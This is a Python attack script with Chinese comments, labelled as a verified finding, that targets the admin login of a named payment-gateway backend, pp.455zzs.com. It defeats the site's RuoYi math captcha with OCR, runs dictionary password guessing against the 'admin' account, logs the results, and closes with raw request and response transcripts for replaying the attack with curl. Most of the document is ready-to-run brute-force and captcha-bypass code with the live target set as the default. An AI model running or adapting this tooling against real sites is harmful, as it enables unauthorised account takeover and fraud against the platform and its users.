# pp.455zzs.com 收款网关后台 —— RuoYi 数学验证码 OCR 自动绕过 + 可脚本化口令猜测
# 验证日期: 2026-11-09 UTC | finding_id 1625 | task#35
#
# 依赖: pip install requests ddddocr opencv-python numpy
# 用法: python pp455zzs_captcha_ocr_login.py --base https://pp.455zzs.com --user admin --pass 123456
#       python pp455zzs_captcha_ocr_login.py --base https://pp.455zzs.com --user admin --dict passwords.txt --interval 1.2

import argparse, base64, io, re, sys, time

import cv2
import ddddocr
import numpy as np
import requests

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

ocr = ddddocr.DdddOcr(beta=True, show_ad=False)


def get_captcha(sess, base):
    """取一张验证码，返回 (uuid, 计算出的答案字符串)。"""
    r = sess.get(base + "/api/captchaImage", timeout=15,
                 headers={"Accept": "application/json"})
    j = r.json()
    if j.get("code") != 200 or "uuid" not in j:
        raise RuntimeError("captchaImage 异常: %r" % j)
    uuid = j["uuid"]
    raw = base64.b64decode(j["img"])
    arr = cv2.imdecode(np.frombuffer(raw, np.uint8), cv2.IMREAD_GRAYSCALE)
    if arr is None:
        raise RuntimeError("img 解码失败")

    # 1) 按暗像素裁剪白边（数学表达式图四周留白很大）
    mask = arr < 128
    ys, xs = np.where(mask)
    if len(xs) and len(ys):
        arr = arr[ys.min():ys.max() + 1, xs.min():xs.max() + 1]
    # 2) 放大 3 倍，提升小字符识别率
    arr = cv2.resize(arr, None, fx=3, fy=3, interpolation=cv2.INTER_CUBIC)
    ok, buf = cv2.imencode(".png", arr)
    text = ocr.classification(buf.tobytes())
    return uuid, solve(text), text


def solve(text):
    """从 OCR 文本里取出 a<op>b 并计算答案；OCR 常带尾部噪声如 '1*0=2' / '7*5-'。"""
    t = (text or "").replace(" ", "")
    t = t.replace("×", "*").replace("x", "*").replace("X", "*")
    m = re.search(r"(\d)([+\-*])(\d)", t)
    if not m:
        return None
    a, op, b = int(m.group(1)), m.group(2), int(m.group(3))
    if op == "+":
        return str(a + b)
    if op == "-":
        return str(a - b)
    return str(a * b)


def try_login(sess, base, user, pwd, retries=3):
    """一次完整尝试：现取码 -> 算答案 -> 同 uuid 提交。返回 (kind, resp_json, raw_text)。"""
    for _ in range(retries):
        uuid, ans, raw_ocr = get_captcha(sess, base)
        if ans is None:
            continue  # OCR 没读出算式，换一张
        body = {"username": user, "password": pwd, "code": ans, "uuid": uuid}
        r = sess.post(base + "/api/user/login", json=body, timeout=15,
                      headers={"Content-Type": "application/json;charset=UTF-8",
                               "Accept": "application/json"})
        txt = r.text
        try:
            j = r.json()
        except Exception:
            return ("unknown", None, txt)
        msg = str(j.get("msg", ""))
        if "验证码" in msg:
            continue  # 36B「验证码错误」：OCR 错，换码重试（这发不算口令错误）
        if "验证码已失效" in msg:
            continue  # uuid 不配套/过期，重新取
        if r.status_code == 200 and j.get("code") == 200:
            return ("success", j, txt)
        # 48B「用户名或密码不正确」= 验证码已过、进入口令校验
        if "用户名或密码" in msg or "密码不正确" in msg:
            return ("badpass", j, txt)
        return ("other", j, txt)
    return ("captcha_failed", None, "OCR/验证码连续失败")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="https://pp.455zzs.com")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--pass", dest="password", default="123456")
    ap.add_argument("--dict", help="口令字典，一行一个；给了就按字典跑")
    ap.add_argument("--interval", type=float, default=1.2)
    ap.add_argument("--out", default="login_attempts.jsonl")
    a = ap.parse_args()

    sess = requests.Session()
    sess.headers.update({"User-Agent": UA})
    sess.trust_env = False  # 本机有 TUN/全局代理时避免串到代理拦截页

    pwds = [a.password]
    if a.dict:
        with open(a.dict, "r", encoding="utf-8", errors="ignore") as f:
            pwds = [ln.strip() for ln in f if ln.strip()]

    # 基线：确认接口形状（GET 应回 Request method 'GET' not supported）
    try:
        r = sess.get(a.base + "/api/user/login", timeout=15)
        print("[baseline] GET /api/user/login ->", r.status_code, r.text[:120])
    except Exception as e:
        print("[baseline] GET 失败:", e)

    with open(a.out, "a", encoding="utf-8") as fo:
        for i, pwd in enumerate(pwds, 1):
            kind, j, txt = try_login(sess, a.base, a.user, pwd)
            print("[%d/%d] %s / %s -> %s %s" % (i, len(pwds), a.user, pwd, kind, txt[:120]))
            fo.write('{"user":%r,"pass":%r,"kind":%r,"resp":%r}\n'
                     % (a.user, pwd, kind, txt))
            fo.flush()
            if kind == "success":
                print("[+] LOGIN SUCCESS: %s / %s" % (a.user, pwd))
                print("[+] resp:", txt[:400])
                return 0
            if kind == "badpass":
                # 关键锚点：走到这里说明验证码已被绕过
                print("    [anchor] 验证码已过，进入口令校验（48B「用户名或密码不正确」）")
            time.sleep(a.interval)
    return 1


if __name__ == "__main__":
    sys.exit(main())


# ---------------------------------------------------------------------------
# 原始请求/响应留档（可脱离脚本用 curl 复现）
# ---------------------------------------------------------------------------
# 1) 取码
#    GET /api/captchaImage HTTP/1.1
#    Host: pp.455zzs.com
#    Accept: application/json
#    -> 200 {"msg":"操作成功","code":200,
#            "uuid":"631ae16c6bb14b128ba2d08dfc2e87ad",
#            "img":"/9j/4AAQSkZJRgAB...（160x60 JPEG，题面如 1*0=?）"}
#
# 2) 提交（code 是计算后的答案，不是表达式本身）
#    POST /api/user/login HTTP/1.1
#    Host: pp.455zzs.com
#    Content-Type: application/json;charset=UTF-8
#
#    {"username":"admin","password":"123456","code":"0",
#     "uuid":"cfa0fb50bd7c4feba5c6301e175356ee"}
#
#    200 48B {"msg":"用户名或密码不正确","code":500}   <- 验证码已过
#    200 36B {"msg":"验证码错误","code":500}           <- OCR 答案错（无效尝试）
#
# 3) 阴性对照
#    GET  /api/user/login              -> {"msg":"Request method 'GET' not supported","code":500}
#    不带 code/uuid 的 POST           -> {"msg":"验证码已失效","code":500}